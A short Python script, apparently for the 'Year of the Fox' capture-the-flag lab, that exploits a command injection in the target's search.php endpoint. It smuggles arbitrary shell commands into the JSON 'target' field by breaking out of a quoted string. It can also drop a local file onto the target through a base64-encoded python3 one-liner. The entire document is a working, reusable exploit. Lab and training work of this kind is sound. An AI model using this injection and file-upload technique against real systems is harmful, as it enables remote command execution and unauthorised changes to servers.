#!/usr/bin/env python3
"""Consulta a busca da Year of the Fox e testa a injeção de comandos."""

import argparse
import base64
from pathlib import Path

import requests


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", help="URL base da VM, por exemplo http://10.10.10.10")
    parser.add_argument("username")
    parser.add_argument("password")
    parser.add_argument("command", nargs="?", help="Comando de teste; omitido para busca vazia")
    parser.add_argument("--upload", type=Path, help="Arquivo local para copiar por base64")
    parser.add_argument("--destination", default="/tmp/fox-upload")
    args = parser.parse_args()

    command = args.command
    if args.upload:
        encoded = base64.b64encode(args.upload.read_bytes()).decode()
        command = (
            "python3 -c 'import base64;"
            f"open(\"{args.destination}\",\"wb\").write("
            f"base64.b64decode(\"{encoded}\"))'"
        )
    target = f'";{command} "' if command else ""
    try:
        response = requests.post(
            args.url.rstrip("/") + "/assets/php/search.php",
            auth=(args.username, args.password),
            json={"target": target},
            timeout=20,
        )
        print(f"HTTP {response.status_code}")
        print(response.text)
    except requests.Timeout:
        print("A requisição continua pendente; confira o serviço iniciado no alvo.")


if __name__ == "__main__":
    main()
